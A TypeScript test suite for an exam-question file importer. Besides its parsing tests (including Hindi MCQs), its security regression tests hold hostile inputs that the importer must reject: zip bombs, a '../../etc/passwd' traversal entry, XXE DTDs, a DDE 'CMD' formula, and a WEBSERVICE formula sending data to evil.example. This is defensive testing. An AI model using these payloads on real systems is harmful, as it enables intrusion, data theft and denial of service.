import test from 'node:test';
import assert from 'node:assert/strict';
import zlib from 'node:zlib';
import {
  MAX_PDF_PAGES,
  MAX_UPLOAD_BYTES,
  parseUploadedQuestionFile
} from './documentImportService.ts';
import {
  MAX_ZIP_ENTRY_UNCOMPRESSED_BYTES,
  parseCsvBufferSafely,
  parseXlsxBufferSafely
} from './safeSpreadsheetParser.ts';

function crc32(buf: Buffer): number {
  let crc = 0xffffffff;
  for (let i = 0; i < buf.length; i++) {
    crc ^= buf[i];
    for (let b = 0; b < 8; b++) {
      crc = (crc >>> 1) ^ (crc & 1 ? 0xedb88320 : 0);
    }
  }
  return (crc ^ 0xffffffff) >>> 0;
}

function buildTestZipArchive(
  entries: Array<{
    name: string;
    data: Buffer;
    compress?: boolean;
    gpFlags?: number;
    overrideUncompressedSize?: number;
  }>
): Buffer {
  const localChunks: Buffer[] = [];
  const cdChunks: Buffer[] = [];
  let offset = 0;

  for (const entry of entries) {
    const nameBuf = Buffer.from(entry.name, 'utf8');
    const compress = entry.compress !== false;
    const compressedData = compress ? zlib.deflateRawSync(entry.data) : entry.data;
    const method = compress ? 8 : 0;
    const checksum = crc32(entry.data);
    const uncompressedSize = entry.overrideUncompressedSize ?? entry.data.length;
    const gpFlags = entry.gpFlags ?? 0;

    const lfh = Buffer.alloc(30 + nameBuf.length);
    lfh.writeUInt32LE(0x04034b50, 0);
    lfh.writeUInt16LE(20, 4);
    lfh.writeUInt16LE(gpFlags, 6);
    lfh.writeUInt16LE(method, 8);
    lfh.writeUInt16LE(0, 10);
    lfh.writeUInt16LE(0, 12);
    lfh.writeUInt32LE(checksum, 14);
    lfh.writeUInt32LE(compressedData.length, 18);
    lfh.writeUInt32LE(uncompressedSize, 22);
    lfh.writeUInt16LE(nameBuf.length, 26);
    lfh.writeUInt16LE(0, 28);
    nameBuf.copy(lfh, 30);

    const cd = Buffer.alloc(46 + nameBuf.length);
    cd.writeUInt32LE(0x02014b50, 0);
    cd.writeUInt16LE(20, 4);
    cd.writeUInt16LE(20, 6);
    cd.writeUInt16LE(gpFlags, 8);
    cd.writeUInt16LE(method, 10);
    cd.writeUInt16LE(0, 12);
    cd.writeUInt16LE(0, 14);
    cd.writeUInt32LE(checksum, 16);
    cd.writeUInt32LE(compressedData.length, 20);
    cd.writeUInt32LE(uncompressedSize, 24);
    cd.writeUInt16LE(nameBuf.length, 28);
    cd.writeUInt16LE(0, 30);
    cd.writeUInt16LE(0, 32);
    cd.writeUInt16LE(0, 34);
    cd.writeUInt16LE(0, 36);
    cd.writeUInt32LE(0, 38);
    cd.writeUInt32LE(offset, 42);
    nameBuf.copy(cd, 46);

    localChunks.push(lfh, compressedData);
    cdChunks.push(cd);
    offset += lfh.length + compressedData.length;
  }

  const cdBuf = Buffer.concat(cdChunks);
  const eocd = Buffer.alloc(22);
  eocd.writeUInt32LE(0x06054b50, 0);
  eocd.writeUInt16LE(0, 4);
  eocd.writeUInt16LE(0, 6);
  eocd.writeUInt16LE(entries.length, 8);
  eocd.writeUInt16LE(entries.length, 10);
  eocd.writeUInt32LE(cdBuf.length, 12);
  eocd.writeUInt32LE(offset, 16);
  eocd.writeUInt16LE(0, 20);

  return Buffer.concat([...localChunks, cdBuf, eocd]);
}

function escapeXml(value: unknown): string {
  return String(value ?? '')
    .replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;')
    .replace(/"/g, '&quot;');
}

function colIdxToLetters(colIdx: number): string {
  let n = colIdx + 1;
  let out = '';
  while (n > 0) {
    const rem = (n - 1) % 26;
    out = String.fromCharCode(65 + rem) + out;
    n = Math.floor((n - 1) / 26);
  }
  return out;
}

function buildMinimalXlsxBuffer(
  rows: Array<Array<string | number | { formula?: string; cached?: string | number }>>,
  options?: {
    useSharedStrings?: boolean;
    sheetTarget?: string;
    extraEntries?: Array<{
      name: string;
      data: Buffer;
      compress?: boolean;
      overrideUncompressedSize?: number;
    }>;
  }
): Buffer {
  const sharedStrings: string[] = [];
  const useShared = options?.useSharedStrings !== false;
  const sheetTarget = options?.sheetTarget || 'worksheets/sheet1.xml';

  const rowXmlParts = rows.map((row, rIdx) => {
    const rowNum = rIdx + 1;
    const cellsXml = row
      .map((cell, cIdx) => {
        const ref = `${colIdxToLetters(cIdx)}${rowNum}`;
        if (cell && typeof cell === 'object' && 'formula' in cell) {
          const fXml = cell.formula !== undefined ? `<f>${escapeXml(cell.formula)}</f>` : '';
          const vXml = cell.cached !== undefined ? `<v>${escapeXml(cell.cached)}</v>` : '';
          return `<c r="${ref}" t="str">${fXml}${vXml}</c>`;
        }
        if (typeof cell === 'number') {
          return `<c r="${ref}"><v>${cell}</v></c>`;
        }
        const text = String(cell ?? '');
        if (text === '') return '';
        if (useShared) {
          let ssIdx = sharedStrings.indexOf(text);
          if (ssIdx === -1) {
            ssIdx = sharedStrings.length;
            sharedStrings.push(text);
          }
          return `<c r="${ref}" t="s"><v>${ssIdx}</v></c>`;
        }
        return `<c r="${ref}" t="inlineStr"><is><t>${escapeXml(text)}</t></is></c>`;
      })
      .filter(Boolean)
      .join('');
    return `<row r="${rowNum}">${cellsXml}</row>`;
  });

  const workbookXml =
    `<?xml version="1.0" encoding="UTF-8" standalone="yes"?>` +
    `<workbook xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships">` +
    `<sheets><sheet name="MCQs" sheetId="1" r:id="rId1"/></sheets></workbook>`;

  const relsXml =
    `<?xml version="1.0" encoding="UTF-8" standalone="yes"?>` +
    `<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">` +
    `<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/worksheet" Target="${escapeXml(sheetTarget)}"/>` +
    `</Relationships>`;

  const sheetXml =
    `<?xml version="1.0" encoding="UTF-8" standalone="yes"?>` +
    `<worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><sheetData>` +
    rowXmlParts.join('') +
    `</sheetData></worksheet>`;

  const zipEntries: Array<{
    name: string;
    data: Buffer;
    compress?: boolean;
    overrideUncompressedSize?: number;
  }> = [
    { name: 'xl/workbook.xml', data: Buffer.from(workbookXml, 'utf8') },
    { name: 'xl/_rels/workbook.xml.rels', data: Buffer.from(relsXml, 'utf8') },
    { name: `xl/${sheetTarget.replace(/^\/?xl\//i, '')}`, data: Buffer.from(sheetXml, 'utf8') }
  ];

  if (useShared) {
    const ssXml =
      `<?xml version="1.0" encoding="UTF-8" standalone="yes"?>` +
      `<sst xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" count="${sharedStrings.length}" uniqueCount="${sharedStrings.length}">` +
      sharedStrings.map(s => `<si><t>${escapeXml(s)}</t></si>`).join('') +
      `</sst>`;
    zipEntries.push({ name: 'xl/sharedStrings.xml', data: Buffer.from(ssXml, 'utf8') });
  }

  if (options?.extraEntries) {
    zipEntries.push(...options.extraEntries);
  }

  return buildTestZipArchive(zipEntries);
}

test('parseUploadedQuestionFile parses real XLSX workbook rows (sharedStrings + inline + signed numbers) and flags missing/uncertain keys', async () => {
  const xlsxBuf = buildMinimalXlsxBuffer([
    ['statement', 'optionA', 'optionB', 'optionC', 'optionD', 'correctAnswer', 'explanation', 'subject', 'difficulty', 'marks'],
    [
      'Which constitutional amendment introduced GST in India?',
      '99th Amendment',
      '101st Amendment',
      '102nd Amendment',
      '104th Amendment',
      'B',
      'The 101st Constitutional Amendment Act introduced GST in 2017.',
      'Indian Polity',
      'Medium',
      2
    ],
    [
      'Evaluate -5 + 3 = ?',
      '-2',
      '+2',
      '-8',
      '+8',
      'A',
      'Negative five plus three equals -2.',
      'Mathematics',
      'Easy',
      1
    ],
    [
      'Question missing an option and key',
      'Alpha',
      'Beta',
      '',
      'Delta',
      ''
    ]
  ]);

  const result = await parseUploadedQuestionFile({
    fileName: 'polity_set.xlsx',
    buffer: xlsxBuf,
    defaultSubject: 'General Studies'
  });

  assert.equal(result.fileType, 'XLSX');
  assert.equal(result.extractedCount, 3);
  assert.equal(result.questions[0].correctAnswer, 'B');
  assert.equal(result.questions[0].marks, 2);
  assert.equal(result.questions[0].validationFlags.missingAnswer, false);
  // Signed mathematical numbers like -2 and +2 must remain intact
  assert.equal(result.questions[1].options.A, '-2');
  assert.equal(result.questions[1].options.B, '+2');
  assert.equal(result.questions[2].validationFlags.missingOption, true);
  assert.equal(result.questions[2].validationFlags.missingAnswer, true);
  assert.ok(result.warnings.length > 0);
});

test('parseUploadedQuestionFile parses valid CSV (with RFC-4180 quotes/BOM), TXT, and JSON MCQs', async () => {
  const csvSample =
    '\uFEFFstatement,optionA,optionB,optionC,optionD,correctAnswer,explanation\n' +
    '"Capital of Rajasthan, India?",Jodhpur,"Jaipur ""Pink City""",Udaipur,Kota,B,"Jaipur is capital"\n';

  const csvRes = await parseUploadedQuestionFile({
    fileName: 'rajasthan.csv',
    buffer: Buffer.from(csvSample, 'utf-8'),
    defaultSubject: 'Rajasthan GK'
  });
  assert.equal(csvRes.fileType, 'CSV');
  assert.equal(csvRes.extractedCount, 1);
  assert.equal(csvRes.questions[0].options.B, 'Jaipur "Pink City"');
  assert.equal(csvRes.questions[0].correctAnswer, 'B');

  const txtSample = `1. भारत का संविधान कब लागू हुआ?
A) 26 जनवरी 1950
B) 15 अगस्त 1947
C) 26 नवंबर 1949
D) 2 अक्टूबर 1950
Answer: A
Explanation: भारतीय संविधान 26 जनवरी 1950 को पूर्ण रूप से लागू हुआ।`;

  const txtRes = await parseUploadedQuestionFile({
    fileName: 'hindi_sample.txt',
    buffer: Buffer.from(txtSample, 'utf-8'),
    defaultSubject: 'Indian Polity'
  });
  assert.equal(txtRes.extractedCount, 1);
  assert.equal(txtRes.questions[0].correctAnswer, 'A');

  const jsonRes = await parseUploadedQuestionFile({
    fileName: 'questions.json',
    buffer: Buffer.from(
      JSON.stringify([
        {
          statement: 'Unit of electrical resistance?',
          options: { A: 'Ohm', B: 'Volt', C: 'Ampere', D: 'Watt' },
          correctAnswer: 'A',
          explanation: 'SI unit of electrical resistance is Ohm.'
        }
      ]),
      'utf-8'
    )
  });
  assert.equal(jsonRes.extractedCount, 1);
  assert.equal(jsonRes.questions[0].options.A, 'Ohm');
});

test('Security regression: rejects ZIP decompression bombs (actual & header-spoofed) in XLSX and DOCX before OOM', async () => {
  // 18 MB of repeated zeros compresses down to ~18 KB -> stays tiny (< 8 MB upload cap), triggers decompression bomb guard
  const bombXmlPayload = Buffer.alloc(MAX_ZIP_ENTRY_UNCOMPRESSED_BYTES + 2 * 1024 * 1024, 0x20);
  const xlsxBomb = buildMinimalXlsxBuffer([['statement'], ['Safe row']], {
    extraEntries: [{ name: 'xl/media/bomb.xml', data: bombXmlPayload }]
  });
  assert.ok(xlsxBomb.length < MAX_UPLOAD_BYTES);

  await assert.rejects(
    () => parseUploadedQuestionFile({ fileName: 'bomb.xlsx', buffer: xlsxBomb }),
    /decompression bomb|uncompressed size/i
  );

  // Spoofed Central Directory header lying uncompressedSize = 32 when compressed stream actually inflates > 16 MB
  const spoofedXlsxBomb = buildMinimalXlsxBuffer([['statement'], ['Safe row']], {
    extraEntries: [
      {
        name: 'xl/worksheets/sheet2.xml',
        data: bombXmlPayload,
        overrideUncompressedSize: 32
      }
    ]
  });
  // Verify direct extraction hits hard zlib maxOutputLength ceiling when parsing workbook pointing to sheet2
  const spoofedPointingAtBomb = buildTestZipArchive([
    {
      name: 'xl/workbook.xml',
      data: Buffer.from(
        `<workbook xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"><sheets><sheet name="S" sheetId="1" r:id="rId1"/></sheets></workbook>`
      )
    },
    {
      name: 'xl/_rels/workbook.xml.rels',
      data: Buffer.from(
        `<Relationships><Relationship Id="rId1" Type="worksheet" Target="worksheets/sheet1.xml"/></Relationships>`
      )
    },
    {
      name: 'xl/worksheets/sheet1.xml',
      data: bombXmlPayload,
      overrideUncompressedSize: 32
    }
  ]);

  assert.ok(spoofedPointingAtBomb.length < 100_000);
  assert.ok(spoofedXlsxBomb.length < 100_000);
  await assert.rejects(
    () => parseUploadedQuestionFile({ fileName: 'spoofed_bomb.xlsx', buffer: spoofedPointingAtBomb }),
    /Decompression exceeded safe memory limits|decompression/i
  );

  // DOCX zip bomb blocked before mammoth runs jszip
  const docxBomb = buildTestZipArchive([
    { name: 'word/document.xml', data: Buffer.from('<w:document><w:body><w:p><w:r><w:t>Hello</w:t></w:r></w:p></w:body></w:document>') },
    { name: 'word/huge.xml', data: bombXmlPayload, overrideUncompressedSize: 64 }
  ]);
  await assert.rejects(
    () => parseUploadedQuestionFile({ fileName: 'bomb.docx', buffer: docxBomb }),
    /Decompression exceeded safe memory limits|decompression/i
  );
});

test('Security regression: blocks XXE/DTD XML, path traversal, active macros, dangerous formulas, and prototype pollution', async () => {
  // 1. Path traversal in ZIP archive
  const traversalZip = buildTestZipArchive([
    { name: '../../etc/passwd', data: Buffer.from('root:x:0:0:') },
    { name: 'xl/workbook.xml', data: Buffer.from('<workbook><sheets><sheet name="S" sheetId="1"/></sheets></workbook>') }
  ]);
  await assert.rejects(
    () => parseUploadedQuestionFile({ fileName: 'traversal.xlsx', buffer: traversalZip }),
    /path traversal/i
  );

  // 2. Macro-enabled / embedded VBA project
  const macroXlsx = buildMinimalXlsxBuffer([['statement', 'optionA', 'optionB', 'optionC', 'optionD', 'correctAnswer'], ['Q?', 'A', 'B', 'C', 'D', 'A']], {
    extraEntries: [{ name: 'xl/vbaProject.bin', data: Buffer.from('MZfakevba') }]
  });
  await assert.rejects(
    () => parseUploadedQuestionFile({ fileName: 'macro.xlsx', buffer: macroXlsx }),
    /Macro-enabled|VBA/i
  );

  // 3. XXE / Billion Laughs DTD inside worksheet XML
  const xxeXlsx = buildTestZipArchive([
    { name: 'xl/workbook.xml', data: Buffer.from('<workbook><sheets><sheet name="S" sheetId="1" r:id="rId1"/></sheets></workbook>') },
    { name: 'xl/_rels/workbook.xml.rels', data: Buffer.from('<Relationships><Relationship Id="rId1" Target="worksheets/sheet1.xml"/></Relationships>') },
    { name: 'xl/worksheets/sheet1.xml', data: Buffer.from('<!DOCTYPE foo [<!ENTITY lol "lol">]><worksheet/>') }
  ]);
  await assert.rejects(
    () => parseUploadedQuestionFile({ fileName: 'xxe.xlsx', buffer: xxeXlsx }),
    /DTD|XXE|entity/i
  );

  // 4. Dangerous DDE/command formulas in CSV & XLSX <f> tags are blocked, and passive '=' formulas never execute
  const maliciousCsv = Buffer.from(
    'statement,optionA,optionB,optionC,optionD,correctAnswer\n' +
      '"=CMD|\'/C calc\'!A0",Opt1,Opt2,Opt3,Opt4,A\n',
    'utf8'
  );
  await assert.rejects(
    () => parseUploadedQuestionFile({ fileName: 'dde.csv', buffer: maliciousCsv }),
    /disallowed executable formula/i
  );

  const dangerousFormulaXlsx = buildMinimalXlsxBuffer([
    ['statement', 'optionA', 'optionB', 'optionC', 'optionD', 'correctAnswer'],
    [{ formula: 'WEBSERVICE("https://evil.example/leak")', cached: '0' }, 'A', 'B', 'C', 'D', 'A']
  ]);
  await assert.rejects(
    () => parseUploadedQuestionFile({ fileName: 'formula_exec.xlsx', buffer: dangerousFormulaXlsx }),
    /disallowed executable formula/i
  );

  // Passive formula tag <f>1+1</f> is NOT evaluated and leading '=' is neutralized
  const passiveFormulaParsed = parseXlsxBufferSafely(
    buildMinimalXlsxBuffer([
      ['statement', 'optionA'],
      [{ formula: '1+1', cached: '=1+1' }, 'Plain text']
    ])
  );
  assert.equal(passiveFormulaParsed.rows[0].statement, '1+1');

  // 5. Prototype pollution attempts via __proto__ / constructor column headers
  const protoCsv = parseCsvBufferSafely(
    Buffer.from('__proto__,constructor,statement\npolluted,hacked,Legitimate Question\n', 'utf8')
  );
  assert.equal(({} as Record<string, unknown>).polluted, undefined);
  assert.equal(Object.getPrototypeOf(protoCsv.rows[0]), null);
  assert.equal(protoCsv.rows[0].statement, 'Legitimate Question');
});

test('parseUploadedQuestionFile rejects legacy .doc, oversized (>8 MB) payloads, oversized PDFs (>150 pages), and blank PDFs cleanly', async () => {
  await assert.rejects(
    () =>
      parseUploadedQuestionFile({
        fileName: 'legacy.doc',
        buffer: Buffer.from('dummy content')
      }),
    /\.docx/i
  );

  const oversized = Buffer.alloc(MAX_UPLOAD_BYTES + 1024, 65);
  await assert.rejects(
    () =>
      parseUploadedQuestionFile({
        fileName: 'huge.txt',
        buffer: oversized
      }),
    /8 MB/i
  );

  // Minimal 1-page blank PDF -> 422 scanned PDF detection
  const blankPdf = `%PDF-1.4
1 0 obj << /Type /Catalog /Pages 2 0 R >> endobj
2 0 obj << /Type /Pages /Kids [3 0 R] /Count 1 >> endobj
3 0 obj << /Type /Page /Parent 2 0 R /MediaBox [0 0 200 200] >> endobj
xref
0 4
0000000000 65535 f 
0000000009 00000 n 
0000000058 00000 n 
0000000115 00000 n 
trailer << /Size 4 /Root 1 0 R >>
startxref
190
%%EOF`;

  await assert.rejects(
    () =>
      parseUploadedQuestionFile({
        fileName: 'scanned.pdf',
        buffer: Buffer.from(blankPdf, 'utf-8')
      }),
    /Scanned|स्कैन|corrupted/i
  );

  // Excessive page count PDF (> MAX_PDF_PAGES) rejected before iterating pages
  const kids = Array.from({ length: MAX_PDF_PAGES + 5 }, () => '3 0 R').join(' ');
  const manyPagePdf = `%PDF-1.4
1 0 obj << /Type /Catalog /Pages 2 0 R >> endobj
2 0 obj << /Type /Pages /Kids [${kids}] /Count ${MAX_PDF_PAGES + 5} >> endobj
3 0 obj << /Type /Page /Parent 2 0 R /MediaBox [0 0 200 200] >> endobj
trailer << /Root 1 0 R >>`;
  await assert.rejects(
    () =>
      parseUploadedQuestionFile({
        fileName: 'many_pages.pdf',
        buffer: Buffer.from(manyPagePdf, 'utf-8')
      }),
    /exceeds the maximum supported limit|corrupted/i
  );
});

test('parseUploadedQuestionFile defaults missing marks to 1, preserves explicit marks, and rejects non-positive defaultMarks', async () => {
  const txtWithMarks = `1. What is the SI unit of Force?
A) Joule
B) Newton
C) Watt
D) Pascal
Answer: B
Marks: 2.5

2. What is the SI unit of Energy?
A) Joule
B) Newton
C) Watt
D) Ohm
Answer: A`;

  const parsedTxt = await parseUploadedQuestionFile({
    fileName: 'physics.txt',
    buffer: Buffer.from(txtWithMarks, 'utf-8')
  });

  assert.equal(parsedTxt.extractedCount, 2);
  assert.equal(parsedTxt.questions[0].marks, 2.5);
  assert.equal(parsedTxt.questions[1].marks, 1);

  const jsonRes = await parseUploadedQuestionFile({
    fileName: 'mixed.json',
    buffer: Buffer.from(
      JSON.stringify([
        {
          statement: 'Q with explicit mark',
          options: { A: '1', B: '2', C: '3', D: '4' },
          correctAnswer: 'A',
          marks: 4
        },
        {
          statement: 'Q without mark uses defaultMarks',
          options: { A: '1', B: '2', C: '3', D: '4' },
          correctAnswer: 'B'
        }
      ]),
      'utf-8'
    ),
    defaultMarks: 1.5
  });

  assert.equal(jsonRes.questions[0].marks, 4);
  assert.equal(jsonRes.questions[1].marks, 1.5);

  await assert.rejects(
    () =>
      parseUploadedQuestionFile({
        fileName: 'physics.txt',
        buffer: Buffer.from(txtWithMarks, 'utf-8'),
        defaultMarks: 0
      }),
    /positive|400|0 से बड़ा/i
  );
});

test('parseUploadedQuestionFile parses real multi-part OOXML DOCX (with styles, rels, Hindi/English MCQs, and printerSettings binary)', async () => {
  const paragraphs = [
    '1. Which Article of the Indian Constitution abolishes Untouchability?',
    'A) Article 14',
    'B) Article 17',
    'C) Article 19',
    'D) Article 21',
    'Answer: B',
    'Explanation: Article 17 abolishes untouchability and forbids its practice.',
    'Marks: 2',
    '',
    '2. राजस्थान का राज्य पक्षी कौन-सा है?',
    'A) मोर',
    'B) गोडावण',
    'C) हंस',
    'D) तोता',
    'Answer: B',
    'Explanation: गोडावण (Great Indian Bustard) राजस्थान का राज्य पक्षी है।'
  ];

  const docBodyXml = paragraphs
    .map(p => `<w:p><w:r><w:t>${escapeXml(p)}</w:t></w:r></w:p>`)
    .join('');

  const realDocxBuffer = buildTestZipArchive([
    {
      name: '[Content_Types].xml',
      data: Buffer.from(
        `<?xml version="1.0" encoding="UTF-8" standalone="yes"?>` +
          `<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">` +
          `<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>` +
          `<Default Extension="xml" ContentType="application/xml"/>` +
          `<Default Extension="bin" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.printerSettings"/>` +
          `<Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/>` +
          `</Types>`
      )
    },
    {
      name: '_rels/.rels',
      data: Buffer.from(
        `<?xml version="1.0" encoding="UTF-8" standalone="yes"?>` +
          `<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">` +
          `<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="word/document.xml"/>` +
          `</Relationships>`
      )
    },
    {
      name: 'word/styles.xml',
      data: Buffer.from(
        `<?xml version="1.0" encoding="UTF-8"?><w:styles xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"/>`
      )
    },
    {
      name: 'word/printerSettings/printerSettings1.bin',
      data: Buffer.from([0x01, 0x02, 0x03, 0x04])
    },
    {
      name: 'word/document.xml',
      data: Buffer.from(
        `<?xml version="1.0" encoding="UTF-8" standalone="yes"?>` +
          `<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body>${docBodyXml}</w:body></w:document>`
      )
    }
  ]);

  const parsedDocx = await parseUploadedQuestionFile({
    fileName: 'real_polity_exam.docx',
    buffer: realDocxBuffer,
    defaultSubject: 'General Knowledge',
    defaultDifficulty: 'Medium'
  });

  assert.equal(parsedDocx.fileType, 'DOCX');
  assert.equal(parsedDocx.extractedCount, 2);
  assert.equal(parsedDocx.questions[0].correctAnswer, 'B');
  assert.equal(parsedDocx.questions[0].marks, 2);
  assert.match(parsedDocx.questions[0].options.B, /Article 17/);
  assert.equal(parsedDocx.questions[1].correctAnswer, 'B');
  assert.equal(parsedDocx.questions[1].options.B, 'गोडावण');
});

test('parseUploadedQuestionFile handles namespaced OOXML XLSX (<x:worksheet>, <x:row>, <x:c>, ./worksheets/sheet1.xml, rich text & ruby)', async () => {
  const namespacedWorkbook =
    `<?xml version="1.0" encoding="UTF-8"?>` +
    `<x:workbook xmlns:x="http://schemas.openxmlformats.org/spreadsheetml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships">` +
    `<x:sheets><x:sheet name="Sheet1" sheetId="1" r:id="rId1"/></x:sheets></x:workbook>`;

  const rels =
    `<?xml version="1.0" encoding="UTF-8"?>` +
    `<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">` +
    `<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/worksheet" Target="./worksheets/sheet1.xml"/>` +
    `</Relationships>`;

  const sharedStrings =
    `<?xml version="1.0" encoding="UTF-8"?>` +
    `<x:sst xmlns:x="http://schemas.openxmlformats.org/spreadsheetml/2006/main">` +
    `<x:si><x:t>statement</x:t></x:si>` +
    `<x:si><x:t>optionA</x:t></x:si>` +
    `<x:si><x:t>optionB</x:t></x:si>` +
    `<x:si><x:t>optionC</x:t></x:si>` +
    `<x:si><x:t>optionD</x:t></x:si>` +
    `<x:si><x:t>correctAnswer</x:t></x:si>` +
    `<x:si><x:r><x:t>SI unit of </x:t></x:r><x:r><x:t xml:space="preserve">Power?</x:t></x:r><x:rPh><x:t>ruby</x:t></x:rPh></x:si>` +
    `</x:sst>`;

  const worksheet =
    `<?xml version="1.0" encoding="UTF-8"?>` +
    `<x:worksheet xmlns:x="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><x:sheetData>` +
    `<x:row r="1">` +
    `<x:c r="A1" t="s"><x:v>0</x:v></x:c>` +
    `<x:c r="B1" t="s"><x:v>1</x:v></x:c>` +
    `<x:c r="C1" t="s"><x:v>2</x:v></x:c>` +
    `<x:c r="D1" t="s"><x:v>3</x:v></x:c>` +
    `<x:c r="E1" t="s"><x:v>4</x:v></x:c>` +
    `<x:c r="F1" t="s"><x:v>5</x:v></x:c>` +
    `</x:row>` +
    `<x:row r="2">` +
    `<x:c r="A2" t="s"><x:v>6</x:v></x:c>` +
    `<x:c r="B2" t="inlineStr"><x:is><x:t>Watt</x:t></x:is></x:c>` +
    `<x:c r="C2" t="inlineStr"><x:is><x:t>Joule</x:t></x:is></x:c>` +
    `<x:c r="D2" t="inlineStr"><x:is><x:t>Volt</x:t></x:is></x:c>` +
    `<x:c r="E2" t="inlineStr"><x:is><x:t>Tesla</x:t></x:is></x:c>` +
    `<x:c r="F2" t="inlineStr"><x:is><x:t>A</x:t></x:is></x:c>` +
    `</x:row>` +
    `</x:sheetData></x:worksheet>`;

  const xlsxBuf = buildTestZipArchive([
    { name: 'xl/workbook.xml', data: Buffer.from(namespacedWorkbook, 'utf8') },
    { name: 'xl/_rels/workbook.xml.rels', data: Buffer.from(rels, 'utf8') },
    { name: 'xl/sharedStrings.xml', data: Buffer.from(sharedStrings, 'utf8') },
    { name: 'xl/worksheets/sheet1.xml', data: Buffer.from(worksheet, 'utf8') }
  ]);

  const parsed = await parseUploadedQuestionFile({
    fileName: 'namespaced.xlsx',
    buffer: xlsxBuf,
    defaultSubject: 'Physics'
  });

  assert.equal(parsed.fileType, 'XLSX');
  assert.equal(parsed.extractedCount, 1);
  assert.equal(parsed.questions[0].statement, 'SI unit of Power?');
  assert.equal(parsed.questions[0].options.A, 'Watt');
  assert.equal(parsed.questions[0].correctAnswer, 'A');
});

test('Security regression: blocks padded (>8 KB) XXE in DOCX, duplicate ZIP entries, and ActiveX/VBA in DOCX', async () => {
  // 1. XXE/DOCTYPE hidden after 10 KB of XML comment padding inside word/document.xml
  const padding = `<!-- ${'A'.repeat(10_500)} -->`;
  const paddedXxeDocx = buildTestZipArchive([
    {
      name: 'word/document.xml',
      data: Buffer.from(
        `<?xml version="1.0" encoding="UTF-8"?>${padding}<!DOCTYPE foo [<!ENTITY xxe "leak">]>` +
          `<w:document><w:body><w:p><w:r><w:t>Test</w:t></w:r></w:p></w:body></w:document>`
      )
    }
  ]);
  await assert.rejects(
    () => parseUploadedQuestionFile({ fileName: 'padded_xxe.docx', buffer: paddedXxeDocx }),
    /DTD|XXE|entity/i
  );

  // 2. Duplicate ZIP central directory entries (parser differential evasion)
  const dupZipDocx = buildTestZipArchive([
    {
      name: 'word/document.xml',
      data: Buffer.from('<w:document><w:body><w:p><w:r><w:t>Benign</w:t></w:r></w:p></w:body></w:document>')
    },
    {
      name: 'word/document.xml',
      data: Buffer.from('<!DOCTYPE evil><w:document><w:body><w:p><w:r><w:t>Evil</w:t></w:r></w:p></w:body></w:document>')
    }
  ]);
  await assert.rejects(
    () => parseUploadedQuestionFile({ fileName: 'dup_entry.docx', buffer: dupZipDocx }),
    /duplicate entry/i
  );

  // 3. Embedded ActiveX binary in DOCX
  const activexDocx = buildTestZipArchive([
    {
      name: 'word/document.xml',
      data: Buffer.from('<w:document><w:body><w:p><w:r><w:t>Hello</w:t></w:r></w:p></w:body></w:document>')
    },
    {
      name: 'word/activeX/activeX1.bin',
      data: Buffer.from('MZfakeactivex')
    }
  ]);
  await assert.rejects(
    () => parseUploadedQuestionFile({ fileName: 'activex.docx', buffer: activexDocx }),
    /Macro-enabled|VBA/i
  );
});
